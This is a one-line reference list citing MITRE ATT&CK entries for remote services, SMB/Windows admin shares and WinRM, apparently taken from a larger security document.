- MITRE ATT&CK — [T1021: Remote Services](https://attack.mitre.org/techniques/T1021/), [T1021.002: SMB/Windows Admin Shares](https://attack.mitre.org/techniques/T1021/002/), [T1021.006: WinRM](https://attack.mitre.org/techniques/T1021/006/)
